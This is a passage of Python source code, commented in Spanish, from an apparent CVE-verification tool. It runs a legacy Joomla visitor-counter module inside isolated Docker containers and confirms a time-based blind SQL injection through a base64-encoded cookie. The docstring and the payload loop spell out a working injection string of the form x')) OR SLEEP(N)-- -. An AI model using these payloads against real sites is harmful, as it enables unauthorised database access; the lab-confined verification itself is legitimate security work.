                   "docker-php-ext-install mysqli >/tmp/ext.log 2>&1; php -m | grep -qi mysqli && echo BINORACLE_OK",
                   timeout=timeout)
        return "BINORACLE_OK" in (r.stdout or "")

    def copy_in(self, host_path: str, container_path: str):
        self.sh("cp", host_path, f"{self.php}:{container_path}", timeout=60)

    def run_harness(self, entry_relpath: str, class_name: str, cookie_name: str,
                    cookie_value: Optional[str], timeout: float) -> Tuple[Optional[float], str]:
        """cookie_value=None -> sin cookie (ejecucion semilla); cualquier otro string (incluida
        la cadena vacia) -> se manda esa cookie."""
        env = ["-e", f"MVC_DB_HOST={self.mysql}", "-e", "MVC_DB_USER=legacysqli",
              "-e", f"MVC_DB_PASS={self.db_pw}", "-e", "MVC_DB_NAME=legacysqli",
              "-e", "MVC_DB_PREFIX=jos_", "-e", f"MVC_ENTRY_FILE={entry_relpath}",
              "-e", f"MVC_CLASS_NAME={class_name}", "-e", f"MVC_COOKIE_NAME={cookie_name}"]
        if cookie_value is not None:
            env += ["-e", f"MVC_COOKIE_VALUE={cookie_value}"]
        r = self.sh("exec", *env, self.php, "php", "/harness/run_harness.php", timeout=timeout)
        out = (r.stdout or "") + (r.stderr or "")
        m = re.search(r"ELAPSED_SECONDS=([0-9.]+)", out)
        return (float(m.group(1)) if m else None), out

    def teardown(self):
        for kind, name in reversed(self._created):
            try:
                if kind == "container":
                    self.sh("rm", "-f", name, timeout=30)
                elif kind == "network":
                    self.sh("network", "rm", name, timeout=15)
            except Exception:
                pass


def verify_joomla_legacy_module_sqli_cookie(
    ext_source_dir: str, slug: str, entry_relpath: str, class_name: str, cookie_name: str,
    cookie_encoding: str = "base64",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 600.0,
) -> WpVerifyResult:
    """SQLi ciega por tiempo via COOKIE contra una extension Joomla LEGACY (pre-4.0) cuya logica
    vulnerable no se puede ni arrancar en el laboratorio Joomla+MySQL normal de este fichero.

    Nace de investigar CVE-2025-40636 de verdad (mod_vvisit_counter 2.0.4j3 / Vinaora Visitors
    Counter, INCIBE-2025-0540): el cookie `cip_vvisitcounter` se decodifica en base64 y se mete
    SIN escapar dentro de `WHERE ip=UNHEX(SHA1('$ip'))` (helper.php, metodo init(), confirmado
    leyendo el .zip real descargado desde un espejo de archive.org del sitio del propio autor
    -- la version de Joomla Extensions Directory/joomlacode.org ya no existe). Al intentar
    verificarlo en vivo contra el laboratorio Joomla 5 normal de este fichero,
    `extension:install` funciono de verdad (ver el cambio de docstring del modulo -- primera vez
    que se prueba en vivo contra una extension de terceros real), pero la extension misma NUNCA
    llega a ejecutar su SQL: su propio helper.php llama a `$db->query()`, `$db->Quote()`,
    `$db->getErrorNum()`, `$db->getErrorMsg()` -- el API legacy de JDatabaseDriver (Joomla
    <4.0) -- y el paquete `joomla/database` que usan TANTO Joomla 4 como Joomla 5 borro esos
    metodos (confirmado en vivo leyendo su propio DatabaseDriver.php: solo quedan
    `execute()`/`quote()`, en minuscula). Falla con "Call to undefined method" en la primera
    linea que toca la BD, antes de llegar siquiera al SQL inyectable. Y Joomla 3 (la version con
    la que esta extension SI es compatible) no tiene instalador desatendido por CLI en su imagen
    oficial (confirmado leyendo su entrypoint.sh: solo conecta la BD, nunca llama a ningun
    instalador) -- automatizarlo exigiria scriptear el wizard web multi-paso con estado de
    sesion, que no existe en este proyecto y es su propio esfuerzo, no uno que se vaya a forzar
    aqui sin probarlo.

    Por eso esta funcion NO levanta Joomla en absoluto. Levanta solo MySQL + un contenedor
    PHP-CLI con mysqli, les copia el codigo REAL SIN MODIFICAR de la extension (via `docker cp`,
    nunca extraido/reescrito), y ejecuta un arnes minimo (`_LEGACY_STUBS_PHP`) que SOLO repone
    los NOMBRES de metodo que Joomla 4/5 borraron -- cada uno o no hace nada (helpers de UI) o le
    pasa la query a mysqli sin escapar ni reescribir nada, exactamente lo que hacia el driver
    real de Joomla 3. El fichero de la extension (`entry_relpath`, p.ej. 'helper.php') se
    `require`a tal cual viene en el .zip, y se instancia `class_name` con un objeto $params de
    pega cuyo `get($k, $default)` siempre devuelve el default de PHP del propio codigo -- el
    equivalente a "modulo recien instalado, sin tocar su configuracion", que es precisamente
    como el aviso de INCIBE describe el alcance (reproducible en cualquier pagina donde el
    modulo se renderice, con su configuracion de fabrica).

    El oraculo es por TIEMPO (igual que verify_generic_sqli_blind en genericverify.py, mismo
    umbral: mediana de 2 controles + la mitad del SLEEP pedido, y solo verified=True si 2
    repeticiones INDEPENDIENTES del mismo payload superan el umbral) -- pero los contextos de
    ruptura (`_LEGACY_SQLI_CONTEXTS`) incluyen variantes con DOS y TRES parentesis de cierre que
    genericverify.py no trae, porque el SQL legacy de Joomla tipicamente envuelve el valor en
    funciones anidadas (`UNHEX(SHA1('$val'))`, confirmado en vivo contra este mismo CVE).

    Confirmado en vivo durante el desarrollo de esta funcion, contra el .zip real descargado
    (nunca contra produccion ni contra ningun sitio de terceros): la cookie
    `cip_vvisitcounter=base64("x')) OR SLEEP(N)-- -")` retraso la ejecucion ~N segundos de forma
    PROPORCIONAL (N=0 -> ruido; N=2 -> ~2.0s dos veces; N=5 -> ~5.0s dos veces) frente a una
    linea base de ~0.02s con una cookie benigna -- ver ROADMAP.md para el detalle completo y los
    numeros reales. Esa prueba exacta no esta congelada aqui como test (el .zip descargado no se
    commitea, por politica del proyecto); el test que acompana a esta funcion usa una extension
    SINTETICA que reproduce la misma forma (cookie base64 -> SQL legacy sin escapar).

    Limitaciones honestas (a diferencia de verify_joomla_account_takeover/deserialization, que
    corren contra un Joomla real completo):
      - Asume un constructor `__construct(&$params)` al estilo modulo/plugin Joomla clasico; si
        la extension real tiene otra forma (parametros distintos, logica repartida entre varias
        clases que no se instancian solo con `new $class_name($params)`), esta funcion no aplica.
      - No verifica el RENDER HTML de la pagina ni ninguna otra parte de la extension -- solo el
        canal de tiempo del efecto secundario en BD de instanciar la clase.
      - Solo MySQL (SLEEP()); no intenta dialectos de otros motores como si hace
        verify_generic_sqli_blind, porque el API legacy de JDatabaseDriver que motiva esta
        funcion es, en la practica, siempre MySQL/MySQLi en extensiones Joomla de esta era.
      - NO esta enganchada todavia al despacho automatico de investigate_cve en cve_agent.py
        (que solo conoce verify_joomla_account_takeover/verify_joomla_deserialization) -- se deja
        como seguimiento explicito en ROADMAP.md en vez de forzar esa integracion sin poder
        probarla con otro CVE real de esta misma forma.
    """
    step = on_step or (lambda _m: None)
    res = WpVerifyResult()
    t0 = time.time()

    if not _docker_daemon_ok():
        res.available = False
        res.detail = "sin daemon Docker alcanzable (o sin CLI de docker instalado)"
        res.limitations.append("verificacion dinamica NO intentada: revisa que Docker Desktop/"
                               "dockerd este arrancado")
        return res
    entry_abs = os.path.join(ext_source_dir, slug, entry_relpath)
    if not os.path.isfile(entry_abs):
        res.detail = f"no se encuentra {entry_relpath!r} dentro de {slug}/"
        res.limitations.append("entry_relpath debe ser la ruta (relativa al slug) del fichero "
                               "PHP que define la clase con la logica vulnerable")
        return res
    if not re.match(r"^[A-Za-z_][A-Za-z0-9_]*$", class_name):
        res.detail = f"class_name invalido: {class_name!r}"
        return res
    if not re.match(r"^[A-Za-z0-9_]+$", cookie_name):
        res.detail = f"cookie_name invalido: {cookie_name!r}"
        return res
    if cookie_encoding not in ("base64", "raw"):
        res.detail = f"cookie_encoding invalido: {cookie_encoding!r} (usa 'base64' o 'raw')"
        return res

    def encode_cookie(raw: str) -> str:
        return base64.b64encode(raw.encode()).decode() if cookie_encoding == "base64" else raw

    harness_dir = tempfile.mkdtemp(prefix="binoracle_legacysqli_")
    lab = None
    try:
        with open(os.path.join(harness_dir, "stubs.php"), "w") as f:
            f.write(_LEGACY_STUBS_PHP)
        with open(os.path.join(harness_dir, "run_harness.php"), "w") as f:
            f.write(_LEGACY_HARNESS_PHP)

        lab = _LegacySqlHarnessLab(_token())
        step("levantando laboratorio aislado (solo MySQL + PHP-CLI, SIN Joomla) para ejecutar "
             "el codigo real de la extension fuera del CMS...")
        lab.setup_network()
        if not lab.start_mysql(secrets.token_urlsafe(16)):
            res.detail = f"MySQL no se pudo arrancar: {lab._last_run_error}"
            return res
        if not lab.mysql_ready():
            res.detail = "MySQL no respondio a tiempo"
            return res
        step("MySQL listo; arrancando PHP-CLI e instalando mysqli...")
        if not lab.start_php():
            res.detail = f"PHP-CLI no se pudo arrancar: {lab._last_run_error}"
            return res
        if not lab.php_mysqli_ready():
            res.detail = "no se pudo instalar la extension mysqli en el contenedor PHP-CLI"
            return res
        lab.copy_in(harness_dir, "/harness")
        lab.copy_in(os.path.join(ext_source_dir, slug), "/module")

        res.evidence.update({"entry_file": entry_relpath, "class_name": class_name,
                             "cookie_name": cookie_name, "cookie_encoding": cookie_encoding})

        step("ejecucion semilla (sin cookie) -- deja una fila real en la BD para que el "
             "oraculo por tiempo tenga algo contra lo que evaluar el WHERE inyectado...")
        seed_elapsed, seed_out = lab.run_harness(entry_relpath, class_name, cookie_name,
                                                 cookie_value=None, timeout=30.0)
        if seed_elapsed is None:
            res.detail = ("la ejecucion semilla (sin cookie) no produjo una medida de tiempo -- "
                         "la extension no es compatible con este arnes (ver logs)")
            res.logs.append("salida semilla:\n" + seed_out[-2000:])
            res.limitations.append("este arnes solo repone los nombres de JFactory/"
                                   "JDatabaseDriver/JURI/JError/JLanguage*/JFile/JBrowser que "
                                   "el codigo de este CVE concreto necesito; otra extension "
                                   "puede necesitar API adicional que este arnes no cubre")
            return res
        step(f"ejecucion semilla OK ({seed_elapsed:.3f}s). Midiendo linea base con una cookie "
             f"benigna (2 peticiones independientes)...")

        benign = encode_cookie("1.2.3.4")
        base_times = []
        for _ in range(2):
            t, _o = lab.run_harness(entry_relpath, class_name, cookie_name, cookie_value=benign,
                                    timeout=30.0)
            if t is not None:
                base_times.append(t)
        if not base_times:
            res.detail = "las ejecuciones de control (cookie benigna) fallaron"
            return res
        base_times.sort()
        base_median = base_times[len(base_times) // 2]
        res.evidence["tiempo_base_mediana_s"] = round(base_median, 3)
        threshold = base_median + (_LEGACY_SQLI_SLEEP_SECONDS / 2)

        tried: List[dict] = []
        found = False
        for ctx in _LEGACY_SQLI_CONTEXTS:
            if found:
                break
            for cm in _LEGACY_SQLI_COMMENTS:
                if budget_s - (time.time() - t0) < 20:
                    res.limitations.append("presupuesto de tiempo agotado antes de agotar todas "
                                           "las combinaciones de contexto/comentario")
                    break
                raw_payload = f"x{ctx} OR SLEEP({_LEGACY_SQLI_SLEEP_SECONDS:.0f}){cm}"
                cookie_val = encode_cookie(raw_payload)
                step(f"probando cookie {cookie_name}={raw_payload!r} ({cookie_encoding}, "
                     f"time-based)...")
                timeout_s = _LEGACY_SQLI_SLEEP_SECONDS + 20
                t1, _o1 = lab.run_harness(entry_relpath, class_name, cookie_name, cookie_val,
                                          timeout_s)
                t2, _o2 = lab.run_harness(entry_relpath, class_name, cookie_name, cookie_val,
                                          timeout_s)
                entry = {"payload_crudo": raw_payload, "tiempo_1_s": round(t1, 3) if t1 else None,
                        "tiempo_2_s": round(t2, 3) if t2 else None}
                tried.append(entry)
                if t1 is not None and t2 is not None and t1 >= threshold and t2 >= threshold:
                    found = True
                    res.evidence["payload_ganador_crudo"] = raw_payload
                    res.evidence["cookie_ganadora"] = cookie_val
                    res.evidence["tiempo_1_ganador_s"] = round(t1, 3)
                    res.evidence["tiempo_2_ganador_s"] = round(t2, 3)
                    step(f"VERIFICADO: la cookie {cookie_name} con el valor crudo "
                         f"{raw_payload!r} retraso la ejecucion real del codigo sin modificar "
                         f"~{round((t1 + t2) / 2, 1)}s de forma CONSISTENTE en 2 repeticiones "
                         f"independientes (linea base {round(base_median, 2)}s) -- SQLi ciega "
                         f"por tiempo via cookie, no ruido.")
                    break

        res.evidence["intentos"] = tried
        shots: list = []
        if found:
            res.verified = True
            res.ok = True
            t1_w = res.evidence.get("tiempo_1_ganador_s", 0)
            t2_w = res.evidence.get("tiempo_2_ganador_s", 0)
            body = (f"cookie: {cookie_name}={res.evidence['payload_ganador_crudo']}\n"
                    f"linea_base: {round(base_median, 3)}s\n"
                    f"tiempo_1: {t1_w}s  tiempo_2: {t2_w}s\n"
                    f"threshold: {round(threshold, 3)}s")
            _png = _screenshot_response(f"php-cli://{slug}/{entry_relpath}", "PHP-CLI", 0, body)
            if _png:
                shots.append({"png_b64": _png,
                               "caption_es": f"VERIFICADO — SQLi ciega por tiempo (cookie), payload={res.evidence['payload_ganador_crudo']!r}",
                               "url": f"php-cli://{slug}/{entry_relpath}"})
            res.detail = (f"SQLI CIEGA POR TIEMPO (via cookie) confirmada: la cookie "
                          f"{cookie_name} con valor crudo {res.evidence['payload_ganador_crudo']!r} "
                          f"retraso la ejecucion real del codigo fuente SIN MODIFICAR de forma "
                          f"consistente en 2 repeticiones independientes, por encima de la "
                          f"linea base + la mitad del retraso pedido")
        else:
            res.ok = True
            body = (f"linea_base: {round(base_median, 3)}s  threshold: {round(threshold, 3)}s\n"
                    f"intentos: {len(tried)}")
            _png = _screenshot_response(f"php-cli://{slug}/{entry_relpath}", "PHP-CLI", 0, body)
            if _png:
                shots.append({"png_b64": _png,
                               "caption_es": "SQLi ciega cookie no confirmada — línea base y resultados",
                               "url": f"php-cli://{slug}/{entry_relpath}"})
            res.detail = (f"se probaron {len(tried)} combinaciones de contexto/comentario y "
                          f"ninguna retraso la ejecucion de forma consistente -- la SQLi ciega "
                          f"via cookie no se confirmo")
        res.evidence["screenshots"] = shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        step("desmontando el laboratorio (contenedores/red/directorio temporal)...")
        if lab is not None:
            lab.teardown()
        shutil.rmtree(harness_dir, ignore_errors=True)
